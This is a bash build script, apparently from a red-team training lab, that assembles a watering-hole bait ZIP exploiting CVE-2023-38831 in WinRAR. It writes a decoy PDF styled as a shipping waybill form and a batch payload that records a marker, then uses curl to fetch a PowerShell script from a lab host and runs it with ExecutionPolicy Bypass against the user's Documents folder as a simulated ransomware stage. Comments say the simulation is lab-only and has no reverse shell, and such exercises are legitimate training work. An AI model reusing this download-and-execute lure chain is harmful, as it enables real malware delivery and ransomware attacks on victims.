#!/bin/bash
# ============================================================
# 4단계 — 워터링홀 모사 ZIP 빌드 (A4-01)
# ============================================================
# 2단계 CVE-2023-38831 구조를 재사용하되,
# 페이로드는 실행 표식 파일 생성만 (리버스셸 없음).
# 거래처 단말이 랩 밖 기기일 수 있으므로 (S-06).
#
# Git에 커밋하지 않는다 (S-07, .gitignore: *.zip).
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
BUILD_DIR="$SCRIPT_DIR/build"
mkdir -p "$BUILD_DIR"

# 더미 운송장 양식 (원본 파일명과 동일하게)
BAIT_NAME="skylogis_waybill_form"
DECOY="$BUILD_DIR/decoy.pdf"

# 최소 PDF 생성
cat > "$DECOY" <<'PDF'
%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/MediaBox[0 0 612 792]/Parent 2 0 R/Resources<<>>>>endobj
xref
0 4
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
trailer<</Size 4/Root 1 0 R>>
startxref
226
%%EOF
PDF

# SKYLOCK 랜섬웨어 모사 페이로드 (리버스셸 없음 — S-06, XOR 가역 암호화 D-56)
# 거래처 VM은 랩 내부에서만 운영 (S-07)
PAYLOAD="$BUILD_DIR/marker.cmd"
cat > "$PAYLOAD" <<'BAT'
@echo off
REM 4단계 워터링홀 → SKYLOCK 랜섬웨어 모사 (S-06, S-08)
REM 실제 암호화 없음. 확장자 변경 + 랜섬노트만.
echo [STAGE4] Watering hole payload executed > "%TEMP%\skylogis_stage4_marker.txt"
echo Timestamp: %DATE% %TIME% >> "%TEMP%\skylogis_stage4_marker.txt"
echo User: %USERNAME% >> "%TEMP%\skylogis_stage4_marker.txt"
curl -s http://10.30.10.20:8080/skylock.ps1 -o %TEMP%\skylock.ps1
powershell -ExecutionPolicy Bypass -File %TEMP%\skylock.ps1 -TargetDir "%USERPROFILE%\Documents"
BAT

# CVE-2023-38831 ZIP 빌드 (2단계 빌더 재사용)
echo "=============================================="
echo " 4단계: 워터링홀 모사 ZIP 빌드"
echo "=============================================="
python3 "$SCRIPT_DIR/../stage2-phishing-winrar/01-build-cve-2023-38831.py" \
  --decoy "$DECOY" \
  --payload "$PAYLOAD" \
  --output "$BUILD_DIR/${BAIT_NAME}.zip" \
  --bait-name "$BAIT_NAME"

echo ""
echo "── 다음: 웹 EC2 셸에서 02-replace-portal-download.sh 참고 ──"
